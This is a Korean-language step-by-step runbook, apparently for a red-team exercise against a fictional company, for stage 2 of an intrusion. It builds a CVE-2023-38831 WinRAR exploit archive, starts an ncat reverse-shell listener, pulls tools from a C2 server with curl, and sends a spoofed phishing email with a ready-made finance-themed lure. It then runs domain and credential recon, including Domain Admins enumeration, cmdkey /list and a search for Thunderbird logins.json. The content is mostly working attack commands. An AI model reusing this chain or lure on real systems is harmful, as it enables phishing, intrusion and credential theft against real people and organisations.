# 2단계 — 피싱 메일(CVE-2023-38831) · SKY-PC01 셸 획득

> 1단계 웹 EC2 셸이 살아 있어야 한다. Kali 준비 → 웹 EC2에서 발송 → SKY-PC01 사용자 행위.

## 사전 준비 (Kali)

```bash
# 모사 ZIP 빌드 (CVE-2023-38831 구조)
python3 stage2-phishing-winrar/01-build-cve-2023-38831.py

# C2 리스너 기동 (SKY-PC01 리버스셸 수신)
bash stage2-phishing-winrar/02-c2-listener.sh
# → ncat이 Kali:4444에서 대기
```

---

## STEP 1 — 도구·파일 반입 (1단계 웹 EC2 셸)

> tmux:listener의 웹 EC2 셸에서 수행.

```bash
# swaks 반입 — C2 HTTP에서 다운로드 (T1105)
# Kali 사전 준비: cp /usr/bin/swaks ~/c2-http/swaks
curl -s http://10.30.10.20:8888/swaks -o /tmp/swaks
chmod +x /tmp/swaks
```

```bash
# 모사 ZIP 반입 (Kali HTTP 서버 경유)
# Kali: python3 -m http.server 9999 (또는 C2 HTTP:8888 활용)
curl -o /tmp/phishing.zip http://10.30.10.20:8888/phishing.zip
```

**확인:** `ls -la /tmp/swaks /tmp/phishing.zip`

---

## STEP 2 — 피싱 메일 발송 (웹 EC2 셸)

```bash
# A2-03: 사칭 메일 발송 (D-36: 웹 EC2 → hMailServer)
/tmp/swaks \
  --to kang.hw@skylogis.co \
  --from "이준호 <lee.jh@skylogis.co>" \
  --server 10.20.30.10 \
  --port 25 \
  --header "Subject: [긴급] 하늘그룹 재무팀 결산 누락분 요청" \
  --body "안녕하세요, 물류운영팀 이준호입니다.
하늘그룹(finance@skygroup.co) 재무팀에서 결산 누락분을 긴급 요청했습니다.
첨부 패키지를 확인하시고 오늘 중으로 회신 부탁드립니다.

이준호 드림" \
  --attach /tmp/phishing.zip \
  --attach-name "2026년 12월 결산 제출 패키지.zip"
```

**확인:** swaks 출력에서 `250 OK` 응답 확인.

---

## STEP 3 — 사용자 행위 (SKY-PC01, 팀원이 수동 수행)

> 이 단계는 "피해자 역할" 팀원이 직접 수행한다.

1. **Thunderbird 열기** → 강현우(`kang.hw@skylogis.co`) 메일 확인
2. **첨부 파일 저장** → 바탕화면 등
3. **WinRAR로 열기** → 미끼 문서(`.pdf`) 더블클릭
4. **시각 기록** — 더블클릭한 정확한 시각 (UTC)

**확인:** Kali `02-c2-listener.sh`에서 SKY-PC01 리버스셸 연결 확인.

---

## STEP 4 — PC 정찰 (SKY-PC01 리버스셸)

> Kali 리스너에 연결된 SKY-PC01 셸에서 수행.

```
whoami /all
ipconfig /all
nltest /dclist:skylogis.local
net group "Domain Admins" /domain
```

```
cmdkey /list
dir "%APPDATA%\Thunderbird\Profiles\" /s /b | findstr logins.json
```

**확인할 것:**
- 현재 사용자: `SKYLOGIS\EMP-014` (강현우)
- 도메인: `skylogis.local`
- DA 목록 확인 → 3단계 타겟 선정
- 저장된 자격증명 여부

---

## 완료 체크리스트

- [ ] swaks C2 경유 반입 성공
- [ ] 피싱 메일 hMailServer 경유 발송 완료
- [ ] SKY-PC01 리버스셸 획득 (`EMP-014` 세션)
- [ ] PC 정찰 완료 (도메인 정보 확보)
- [ ] 시각 기록 (메일 발송, 사용자 클릭, 셸 연결)
